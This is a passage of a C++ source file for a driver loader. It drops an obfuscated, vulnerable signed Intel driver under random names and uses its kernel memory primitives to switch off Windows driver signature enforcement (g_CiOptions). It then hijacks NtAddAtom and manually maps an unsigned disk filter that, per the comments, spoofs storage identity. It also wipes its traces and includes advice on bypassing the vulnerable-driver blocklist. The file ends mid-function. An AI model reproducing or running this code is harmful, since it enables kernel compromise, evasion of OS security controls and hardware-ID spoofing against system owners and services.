// OemCfgLoader.cpp - free BYOVD loader for the kaspoof disk filter.
//
// Loads the signed vulnerable Intel Ethernet diagnostics driver (iqvw64e.sys)
// as a temporary service, uses its arbitrary kernel read/write/map primitives
// to temporarily clear ci.dll!g_CiOptions, starts the unsigned OemCfgFilter
// kernel service, then restores g_CiOptions and unloads the vulnerable driver.
//
// The disk filter (lab/driver/OemCfgFilter.c) attaches to the existing
// \Device\HarddiskN\DRN stacks at runtime and intercepts storage identity
// IOCTLs. It does not need UpperFilters or a boot-start service, and is
// reloaded after each reboot (two-phase design).
//
// Commands:
//   probe  <vuln.sys>                 print ci.dll CiPolicy candidate values
//   load   <vuln.sys> <driver.sys> [seed]
//   status                            exit 0 if the filter control device answers
//   unload                            stop filter (keeps service registration)
//   remove                            stop filter and remove service key
//
// Exit codes: 0 ok, 1 failure, 2 usage.

#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <windows.h>
#include <winternl.h>
#include <winsvc.h>
#include <cstdio>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

#include "oemcfg_blobs.h"

#ifndef STATUS_IMAGE_CERT_REVOKED
#define STATUS_IMAGE_CERT_REVOKED ((NTSTATUS)0xC0000428L)
#endif
#ifndef STATUS_OBJECT_NAME_COLLISION
#define STATUS_OBJECT_NAME_COLLISION ((NTSTATUS)0xC0000035L)
#endif

typedef NTSTATUS(NTAPI* NtLoadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtUnloadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtQuerySystemInformationFn)(ULONG, PVOID, ULONG, PULONG);
typedef LONG(WINAPI* RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
typedef NTSTATUS(NTAPI* RtlAdjustPrivilegeFn)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static std::wstring g_vulnServiceName;
static std::wstring g_vulnServiceRegPath;
static std::wstring g_vulnTempPath;
static const wchar_t* kFilterCtlPath = L"\\\\.\\OemCfgFilterCtl";
static const wchar_t* kSeedRegPath = L"SOFTWARE\\OemCfg";
static const wchar_t* kOldFilterRegPath = L"SYSTEM\\CurrentControlSet\\Services\\OemCfgFilter";

#define IOCTL_IQVW64E 0x80862007u
#define OEMCFG_IOCTL_STATS 0x00222000u

typedef struct _OEMCFG_STATS {
    uint32_t magic;
    uint32_t total_dev_control;
    uint32_t storage_query;
    uint32_t prop_device;
    uint32_t prop_unique_id;
    uint32_t prop_device_id;
    uint32_t prop_protocol;
    uint32_t patch_requests;
    uint32_t patch_completed;
    uint32_t code_count;
    uint32_t last_codes[8];
    uint32_t attached_count;
    uint32_t detached;
} OEMCFG_STATS;

typedef struct _COPY_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t source;
    uint64_t destination;
    uint64_t length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_physical_address;
    uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_value;
    uint64_t return_virtual_address;
    uint64_t physical_address_to_map;
    uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint64_t reserved2;
    uint64_t virt_address;
    uint64_t reserved3;
    uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;

typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, *PRTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, *PRTL_PROCESS_MODULES;

static HANDLE g_vulnDevice = INVALID_HANDLE_VALUE;
static NtLoadDriverFn g_NtLoadDriver = nullptr;
static NtUnloadDriverFn g_NtUnloadDriver = nullptr;
static NtQuerySystemInformationFn g_NtQuerySystemInformation = nullptr;
static RtlGetVersionFn g_RtlGetVersion = nullptr;
static RtlAdjustPrivilegeFn g_RtlAdjustPrivilege = nullptr;

static void LogLine(const std::wstring&) { }
static std::wstring RandomHex(size_t count) {
    LARGE_INTEGER q{};
    QueryPerformanceCounter(&q);
    uint64_t x = (uint64_t)q.QuadPart ^ ((uint64_t)GetCurrentProcessId() << 32) ^ (uint64_t)GetTickCount64();
    static const wchar_t* hex = L"0123456789abcdef";
    std::wstring out;
    out.reserve(count);
    for (size_t i = 0; i < count; ++i) {
        x ^= x << 13; x ^= x >> 7; x ^= x << 17;
        out.push_back(hex[x & 0xF]);
    }
    return out;
}
static bool DecodeBlob(const unsigned char* enc, unsigned size, std::vector<uint8_t>& out) {
    out.resize(size);
    for (unsigned i = 0; i < size; ++i) out[i] = (uint8_t)(enc[i] ^ 0x5A);
    return size > 0;
}

static bool EnablePrivilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) return false;
    LUID luid{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) && GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(token);
    return ok;
}

static void InitNtdll() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) ntdll = LoadLibraryW(L"ntdll.dll");
    g_NtLoadDriver = (NtLoadDriverFn)GetProcAddress(ntdll, "NtLoadDriver");
    g_NtUnloadDriver = (NtUnloadDriverFn)GetProcAddress(ntdll, "NtUnloadDriver");
    g_NtQuerySystemInformation = (NtQuerySystemInformationFn)GetProcAddress(ntdll, "NtQuerySystemInformation");
    g_RtlGetVersion = (RtlGetVersionFn)GetProcAddress(ntdll, "RtlGetVersion");
    g_RtlAdjustPrivilege = (RtlAdjustPrivilegeFn)GetProcAddress(ntdll, "RtlAdjustPrivilege");
}

static bool RegSetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool RegSetString(HKEY root, const wchar_t* subkey, const wchar_t* name, const std::wstring& value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_SZ, (const BYTE*)value.c_str(),
                             (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool DeleteRegTree(HKEY root, const wchar_t* subkey) {
    return RegDeleteTreeW(root, subkey) == ERROR_SUCCESS;
}

static bool RegGetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD* out) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    DWORD type = 0, size = sizeof(DWORD);
    LONG rc = RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)out, &size);
    RegCloseKey(key);
    return rc == ERROR_SUCCESS && type == REG_DWORD && size == sizeof(DWORD);
}

static bool WriteServiceKey(const wchar_t* serviceRegPath, const std::wstring& imagePath) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, serviceRegPath, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS)
        return false;
    std::wstring npath = L"\\??\\" + imagePath;
    bool ok = true;
    ok &= RegSetValueExW(key, L"ImagePath", 0, REG_EXPAND_SZ, (const BYTE*)npath.c_str(),
                         (DWORD)((npath.size() + 1) * sizeof(wchar_t))) == ERROR_SUCCESS;
    DWORD type = 1;
    ok &= RegSetValueExW(key, L"Type", 0, REG_DWORD, (const BYTE*)&type, sizeof(type)) == ERROR_SUCCESS;
    DWORD start = 3; // SERVICE_DEMAND_START
    ok &= RegSetValueExW(key, L"Start", 0, REG_DWORD, (const BYTE*)&start, sizeof(start)) == ERROR_SUCCESS;
    RegCloseKey(key);
    return ok;
}

static std::wstring FullPathOf(const std::wstring& path) {
    wchar_t buf[MAX_PATH * 4];
    DWORD n = GetFullPathNameW(path.c_str(), (DWORD)(sizeof(buf) / sizeof(buf[0])), buf, nullptr);
    if (n == 0 || n >= (DWORD)(sizeof(buf) / sizeof(buf[0]))) return path;
    return std::wstring(buf, n);
}

static std::wstring FileNameOf(const std::wstring& path) {
    size_t pos = path.find_last_of(L"\\/");
    return pos == std::wstring::npos ? path : path.substr(pos + 1);
}

// ---------------------------------------------------------------------------
// Intel vulnerable driver transport (iqvw64e.sys -> \\.\Nal)
// ---------------------------------------------------------------------------

static bool OpenVulnDevice() {
    g_vulnDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    return g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr;
}

static bool LoadVulnDriver(const std::vector<uint8_t>& raw, std::wstring* err) {
    if (raw.empty()) { *err = L"embedded vulnerable driver empty"; return false; }
    if (OpenVulnDevice()) return true;
    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable SeDebugPrivilege/SeLoadDriverPrivilege";
        return false;
    }
    wchar_t tmpDir[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmpDir)) { *err = L"GetTempPathW failed"; return false; }
    g_vulnTempPath = std::wstring(tmpDir) + L"oc_" + RandomHex(16) + L".sys";
    HANDLE hf = CreateFileW(g_vulnTempPath.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                            FILE_ATTRIBUTE_TEMPORARY, nullptr);
    if (hf == INVALID_HANDLE_VALUE || !hf) { *err = L"failed to create temp vulnerable driver file"; g_vulnTempPath.clear(); return false; }
    DWORD written = 0;
    BOOL wok = WriteFile(hf, raw.data(), (DWORD)raw.size(), &written, nullptr);
    CloseHandle(hf);
    if (!wok || written != raw.size()) { DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear(); *err = L"failed to write temp vulnerable driver"; return false; }
    g_vulnServiceName = L"oc" + RandomHex(14);
    g_vulnServiceRegPath = L"SYSTEM\\CurrentControlSet\\Services\\" + g_vulnServiceName;
    if (!WriteServiceKey(g_vulnServiceRegPath.c_str(), g_vulnTempPath)) {
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        *err = L"failed to create vulnerable driver service key";
        return false;
    }
    std::wstring regPath = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + g_vulnServiceName;
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, regPath.c_str());
    NTSTATUS st = g_NtLoadDriver(&us);
    if (!NT_SUCCESS(st)) {
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        wchar_t msg[160];
        swprintf(msg, 160, L"NtLoadDriver(vuln) failed status=0x%08X", (unsigned)st);
        *err = msg;
        if (st == STATUS_IMAGE_CERT_REVOKED)
            *err += L" (blocked by CI vulnerable driver blocklist; disable VulnerableDriverBlocklistEnable / allow the driver)";
        return false;
    }
    if (!OpenVulnDevice()) {
        *err = L"vulnerable driver loaded but \\\\.\\Nal did not open";
        g_NtUnloadDriver(&us);
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        return false;
    }
    return true;
}

static void UnloadVulnDriver() {
    if (g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr) {
        CloseHandle(g_vulnDevice);
        g_vulnDevice = INVALID_HANDLE_VALUE;
    }
    if (!g_vulnServiceName.empty() && g_NtUnloadDriver) {
        std::wstring regPath = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + g_vulnServiceName;
        UNICODE_STRING us{};
        RtlInitUnicodeString(&us, regPath.c_str());
        g_NtUnloadDriver(&us);
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
    }
    if (!g_vulnTempPath.empty()) {
        HANDLE h = CreateFileW(g_vulnTempPath.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE && h) {
            std::vector<uint8_t> zeros(4096, 0);
            DWORD wr = 0;
            for (int i = 0; i < 8; ++i) WriteFile(h, zeros.data(), (DWORD)zeros.size(), &wr, nullptr);
            CloseHandle(h);
        }
        DeleteFileW(g_vulnTempPath.c_str());
        g_vulnTempPath.clear();
    }
    g_vulnServiceName.clear();
    g_vulnServiceRegPath.clear();
}

static bool VulnIoctl(void* buf, DWORD size) {
    DWORD ret = 0;
    return DeviceIoControl(g_vulnDevice, IOCTL_IQVW64E, buf, size, nullptr, 0, &ret, nullptr) != FALSE;
}

static bool ReadKernel(uint64_t address, void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = address;
    info.destination = (uint64_t)(uintptr_t)buffer;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernel(uint64_t address, const void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = (uint64_t)(uintptr_t)buffer;
    info.destination = address;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool GetPhysicalAddress(uint64_t address, uint64_t* outPhys) {
    if (!address || !outPhys) return false;
    GET_PHYS_ADDRESS_BUFFER_INFO info{};
    info.case_number = 0x25;
    info.address_to_translate = address;
    if (!VulnIoctl(&info, sizeof(info))) return false;
    *outPhys = info.return_physical_address;
    return info.return_physical_address != 0;
}

static uint64_t MapIoSpace(uint64_t phys, uint32_t size) {
    MAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x19;
    info.physical_address_to_map = phys;
    info.size = size;
    if (!VulnIoctl(&info, sizeof(info))) return 0;
    return info.return_virtual_address;
}

static bool UnmapIoSpace(uint64_t virt, uint32_t size) {
    UNMAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x1A;
    info.virt_address = virt;
    info.number_of_bytes = size;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernelRo(uint64_t address, const void* buffer, uint32_t size) {
    uint64_t phys = 0;
    if (!GetPhysicalAddress(address, &phys)) return false;
    uint64_t mapped = MapIoSpace(phys, size);
    if (!mapped) return false;
    bool ok = WriteKernel(mapped, buffer, size);
    UnmapIoSpace(mapped, size);
    return ok;
}

static uint64_t GetModuleBase(const wchar_t* leafName) {
    ULONG len = 0;
    g_NtQuerySystemInformation(11 /*SystemModuleInformation*/, nullptr, 0, &len);
    if (!len) return 0;
    std::vector<BYTE> buf(len + 0x1000);
    ULONG ret = 0;
    NTSTATUS st = g_NtQuerySystemInformation(11, buf.data(), (ULONG)buf.size(), &ret);
    if (!NT_SUCCESS(st)) return 0;
    auto* modules = (RTL_PROCESS_MODULES*)buf.data();
    for (ULONG i = 0; i < modules->NumberOfModules; ++i) {
        const char* full = (const char*)modules->Modules[i].FullPathName;
        // ASCII path from kernel; compare leaf case-insensitively.
        std::wstring wpath;
        for (const unsigned char* p = (const unsigned char*)full; *p; ++p) wpath.push_back((wchar_t)*p);
        size_t pos = wpath.find_last_of(L"\\/");
        std::wstring leaf = pos == std::wstring::npos ? wpath : wpath.substr(pos + 1);
        if (_wcsicmp(leaf.c_str(), leafName) == 0) {
            return (uint64_t)(uintptr_t)modules->Modules[i].ImageBase;
        }
    }
    return 0;
}

typedef struct _CI_SECTION_INFO {
    uint64_t base = 0;
    uint32_t rva = 0;
    uint32_t vsize = 0;
    uint32_t rawsize = 0;
    bool found = false;
} CI_SECTION_INFO;

static bool ParseCiPolicySection(uint64_t ciBase, CI_SECTION_INFO* out) {
    BYTE dos[0x40];
    if (!ReadKernel(ciBase, dos, sizeof(dos))) return false;
    auto* dosHdr = (IMAGE_DOS_HEADER*)dos;
    if (dosHdr->e_magic != IMAGE_DOS_SIGNATURE) return false;
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(ciBase + (uint32_t)dosHdr->e_lfanew, &nt, sizeof(nt))) return false;
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    WORD nsec = nt.FileHeader.NumberOfSections;
    if (!nsec || nsec > 96) return false;
    std::vector<IMAGE_SECTION_HEADER> secs(nsec);
    uint64_t secAddr = ciBase + (uint32_t)dosHdr->e_lfanew + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) +
                       nt.FileHeader.SizeOfOptionalHeader;
    if (!ReadKernel(secAddr, secs.data(), (uint64_t)nsec * sizeof(IMAGE_SECTION_HEADER))) return false;
    out->base = ciBase;
    for (WORD i = 0; i < nsec; ++i) {
        char name[9]{};
        memcpy(name, secs[i].Name, 8);
        if (strcmp(name, "CiPolicy") == 0) {
            out->rva = secs[i].VirtualAddress;
            out->vsize = secs[i].Misc.VirtualSize;
            out->rawsize = secs[i].SizeOfRawData;
            out->found = true;
            return true;
        }
    }
    return false;
}

typedef struct _CI_OPTIONS_INFO {
    uint64_t address = 0;
    uint32_t offset = 0;
    uint32_t value = 0;
    CI_SECTION_INFO sec;
} CI_OPTIONS_INFO;

static bool FindCiOptions(CI_OPTIONS_INFO* out) {
    uint64_t ciBase = GetModuleBase(L"ci.dll");
    if (!ciBase) return false;
    CI_SECTION_INFO sec;
    if (!ParseCiPolicySection(ciBase, &sec)) return false;

    RTL_OSVERSIONINFOW osvi{};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
    DWORD build = osvi.dwBuildNumber;

    // g_CiOptions lives in the CiPolicy section: +0x8 on build >= 26100
    // (26H1/24H2 servicing) and +0x4 on older builds. Try preferred first,
    // then the other if the preferred value is not a plausible DSE mask.
    uint32_t candidates[2] = { build >= 26100 ? 8u : 4u, build >= 26100 ? 4u : 8u };
    for (uint32_t off : candidates) {
        if (off + 4 > sec.vsize && sec.vsize != 0) continue;
        uint32_t v = 0;
        if (!ReadKernel(ciBase + sec.rva + off, &v, sizeof(v))) continue;
        if ((v & 0x6u) == 0x6u && v < 0x01000000u) {
            out->address = ciBase + sec.rva + off;
            out->offset = off;
            out->value = v;
            out->sec = sec;
            return true;
        }
    }
    return false;
}

// ---------------------------------------------------------------------------
// Filter driver lifecycle
// ---------------------------------------------------------------------------

static uint64_t GetKernelExport(uint64_t modBase, const char* funcName) {
    if (!modBase || !funcName) return 0;
    IMAGE_DOS_HEADER dos{};
    if (!ReadKernel(modBase, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(modBase + dos.e_lfanew, &nt, sizeof(nt)) || nt.Signature != IMAGE_NT_SIGNATURE) return 0;
    DWORD expRva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD expSize = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!expRva || !expSize || expSize > 0x400000) return 0;
    std::vector<BYTE> dir(expSize);
    if (!ReadKernel(modBase + expRva, dir.data(), expSize)) return 0;
    auto* ed = (IMAGE_EXPORT_DIRECTORY*)dir.data();
    auto inRange = [&](DWORD rva, size_t len) {
        return rva >= expRva && (size_t)(rva - expRva) + len <= expSize;
    };
    if (!inRange(ed->AddressOfNames, 4) || !inRange(ed->AddressOfNameOrdinals, 2) || !inRange(ed->AddressOfFunctions, 4)) return 0;
    auto* names = (DWORD*)(dir.data() + (ed->AddressOfNames - expRva));
    auto* ords = (WORD*)(dir.data() + (ed->AddressOfNameOrdinals - expRva));
    auto* funcs = (DWORD*)(dir.data() + (ed->AddressOfFunctions - expRva));
    for (DWORD i = 0; i < ed->NumberOfNames; ++i) {
        DWORD nameRva = names[i];
        if (!inRange(nameRva, 2)) continue;
        const char* nm = (const char*)(dir.data() + (nameRva - expRva));
        size_t maxLen = expSize - (nameRva - expRva);
        bool match = false;
        for (size_t k = 0; k < maxLen && funcName[k]; ++k) {
            if (nm[k] != funcName[k]) break;
            if (funcName[k + 1] == 0) { match = true; break; }
        }
        if (!match) continue;
        WORD ord = ords[i];
        if (ord >= ed->NumberOfFunctions) return 0;
        DWORD fnRva = funcs[ord];
        if (!fnRva || (fnRva >= expRva && fnRva < expRva + expSize)) return 0;
        return modBase + fnRva;
    }
    return 0;
}

static uint64_t CallKernelFunction(uint64_t target, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4) {
    if (!target) return 0;
    static uint64_t ntBase = 0;
    static uint64_t kernelNtAddAtom = 0;
    static uint64_t userNtAddAtom = 0;
    if (!ntBase) {
        ntBase = GetModuleBase(L"ntoskrnl.exe");
        kernelNtAddAtom = GetKernelExport(ntBase, "NtAddAtom");
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        if (!ntdll) ntdll = LoadLibraryW(L"ntdll.dll");
        userNtAddAtom = (uint64_t)(uintptr_t)GetProcAddress(ntdll, "NtAddAtom");
    }
    if (!kernelNtAddAtom || !userNtAddAtom) return 0;
    BYTE original[12]{};
    if (!ReadKernel(kernelNtAddAtom, original, sizeof(original))) return 0;
    BYTE injected[12] = { 0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xE0 };
    memcpy(injected + 2, &target, sizeof(target));
    if (!WriteKernelRo(kernelNtAddAtom, injected, sizeof(injected))) return 0;
    typedef uint64_t (__fastcall *KernelCallFn)(uint64_t, uint64_t, uint64_t, uint64_t);
    uint64_t result = ((KernelCallFn)(uintptr_t)userNtAddAtom)(a1, a2, a3, a4);
    WriteKernelRo(kernelNtAddAtom, original, sizeof(original));
    return result;
}

static bool MapFilterDriver(const std::vector<uint8_t>& raw, std::wstring* err, uint64_t* outBase) {
    if (raw.size() < sizeof(IMAGE_DOS_HEADER)) {
        *err = L"empty embedded filter image";
        return false;
    }
    auto* dos = (IMAGE_DOS_HEADER*)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        (size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > raw.size()) {
        *err = L"invalid filter PE header";
        return false;
    }
    auto* nt = (IMAGE_NT_HEADERS64*)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        *err = L"filter image is not PE32+";
        return false;
    }
    uint32_t imageSize = nt->OptionalHeader.SizeOfImage;
    uint32_t headerSize = nt->OptionalHeader.SizeOfHeaders;
    if (!imageSize || imageSize > 16 * 1024 * 1024 || headerSize > raw.size()) {
        *err = L"invalid filter image size";
        return false;
    }
    std::vector<uint8_t> img(imageSize, 0);
    memcpy(img.data(), raw.data(), headerSize);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        uint32_t va = sec[i].VirtualAddress;
        uint32_t rawSize = sec[i].SizeOfRawData;
        uint32_t rawOff = sec[i].PointerToRawData;
        uint32_t copyLen = rawSize;
        if (sec[i].Misc.VirtualSize && copyLen > sec[i].Misc.VirtualSize) copyLen = sec[i].Misc.VirtualSize;
        if (copyLen && va < imageSize && rawOff < raw.size()) {
            if (copyLen > imageSize - va) copyLen = imageSize - va;
            if (rawOff + copyLen > raw.size()) copyLen = (uint32_t)(raw.size() - rawOff);
            memcpy(img.data() + va, raw.data() + rawOff, copyLen);
        }
    }

    uint64_t ntBase = GetModuleBase(L"ntoskrnl.exe");
    uint64_t allocFn = GetKernelExport(ntBase, "ExAllocatePoolWithTag");
    uint64_t freeFn = GetKernelExport(ntBase, "ExFreePoolWithTag");
    uint64_t createDrvFn = GetKernelExport(ntBase, "IoCreateDriver");
    if (!ntBase || !allocFn || !createDrvFn) {
        *err = L"failed to resolve ntoskrnl mapping exports";
        return false;
    }

    // Resolve imports in the local copy.
    DWORD impRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    DWORD impSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;
    if (impRva && impSize) {
        if (impRva >= imageSize || impSize > imageSize - impRva) { *err = L"bad import directory"; return false; }
        auto* desc = (IMAGE_IMPORT_DESCRIPTOR*)(img.data() + impRva);
        for (; desc->Name; ++desc) {
            if (desc->Name >= imageSize) { *err = L"bad import module name"; return false; }
            const char* modName = (const char*)(img.data() + desc->Name);
            uint64_t modBase = ntBase;
            if (_stricmp(modName, "ntoskrnl.exe") != 0 && _stricmp(modName, "ntoskrnl") != 0) {
                // Only ntoskrnl imports are expected for this WDM driver.
                *err = L"unexpected import module in filter image";
                return false;
            }
            DWORD thunkRva = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
            if (thunkRva >= imageSize) { *err = L"bad thunk directory"; return false; }
            auto* thunk = (IMAGE_THUNK_DATA64*)(img.data() + thunkRva);
            auto* iat = (IMAGE_THUNK_DATA64*)(img.data() + desc->FirstThunk);
            for (; thunk->u1.AddressOfData; ++thunk, ++iat) {
                if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    *err = L"ordinal import in filter image is unsupported";
                    return false;
                }
                DWORD nameRva = (DWORD)thunk->u1.AddressOfData;
                if (nameRva + 2 >= imageSize) { *err = L"bad import name RVA"; return false; }
                const char* fnName = (const char*)(img.data() + nameRva + 2);
                uint64_t fn = GetKernelExport(modBase, fnName);
                if (!fn) {
                    wchar_t buf[256];
                    swprintf(buf, 256, L"unresolved import: %hs", fnName);
                    *err = buf;
                    return false;
                }
                iat->u1.Function = fn;
            }
        }
    }

    uint64_t poolBase = CallKernelFunction(allocFn, 0 /*NonPagedPool*/, imageSize, 0x46676D4Fu /*'OmgF'*/, 0);
    if (!poolBase || poolBase < 0xFFFF000000000000ULL) {
        *err = L"ExAllocatePoolWithTag returned no executable pool";
        return false;
    }

    // Relocations.
    DWORD relRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD relSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    if (relRva && relSize) {
        if (relRva >= imageSize || relSize > imageSize - relRva) { *err = L"bad relocation directory"; return false; }
        uint64_t delta = poolBase - nt->OptionalHeader.ImageBase;
        BYTE* p = img.data() + relRva;
        BYTE* end = p + relSize;
        while (p + sizeof(IMAGE_BASE_RELOCATION) <= end) {
            auto* blk = (IMAGE_BASE_RELOCATION*)p;
            if (!blk->SizeOfBlock || p + blk->SizeOfBlock > end) break;
            DWORD count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            auto* items = (WORD*)(blk + 1);
            for (DWORD i = 0; i < count; ++i) {
                WORD type = items[i] >> 12;
                WORD off = items[i] & 0x0FFF;
                if (type == IMAGE_REL_BASED_DIR64) {
                    size_t at = (size_t)blk->VirtualAddress + off;
                    if (at + sizeof(uint64_t) > imageSize) { *err = L"bad relocation offset"; return false; }
                    *(uint64_t*)(img.data() + at) += delta;
                }
            }
            p += blk->SizeOfBlock;
        }
    }

    if (!WriteKernel(poolBase, img.data(), imageSize)) {
        if (freeFn) CallKernelFunction(freeFn, poolBase, 0, 0, 0);
        *err = L"failed to write mapped filter image";
        return false;
    }
    uint64_t entry = poolBase + nt->OptionalHeader.AddressOfEntryPoint;
    LogLine(L"map: calling IoCreateDriver(entry)");
    uint64_t status = CallKernelFunction(createDrvFn, 0, entry, 0, 0);
    if ((uint32_t)status != 0) {
        if (freeFn) CallKernelFunction(freeFn, poolBase, 0, 0, 0);
        wchar_t buf[128];
        swprintf(buf, 128, L"IoCreateDriver(map) failed status=0x%08X", (uint32_t)status);
        *err = buf;
        return false;
    }
    if (headerSize && headerSize < imageSize) {
        std::vector<uint8_t> zeros(headerSize, 0);
        WriteKernel(poolBase, zeros.data(), headerSize);
    }
    *outBase = poolBase;
    return true;
}

static bool FilterCtlAnswers() {
